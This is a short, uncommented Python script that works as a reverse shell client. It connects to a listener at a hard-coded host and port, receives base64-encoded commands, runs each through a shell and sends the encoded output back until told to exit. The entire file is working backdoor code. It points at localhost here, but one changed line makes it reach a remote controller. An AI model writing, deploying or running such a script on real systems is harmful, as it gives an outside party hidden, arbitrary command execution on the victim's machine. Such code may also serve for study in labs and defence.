import socket
import base64
import subprocess

HOST = "127.0.0.1"
PORT = 4445

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect((HOST, PORT))

while True:
    data = s.recv(4096)
    cmd = base64.b64decode(data).decode().strip()
    if cmd == "exit":
        break
    result = subprocess.run(cmd, shell=True, capture_output=True, text=True)
    output = result.stdout + result.stderr
    if not output:
        output = "[no output]\n"
    s.send(base64.b64encode(output.encode()))

s.close()
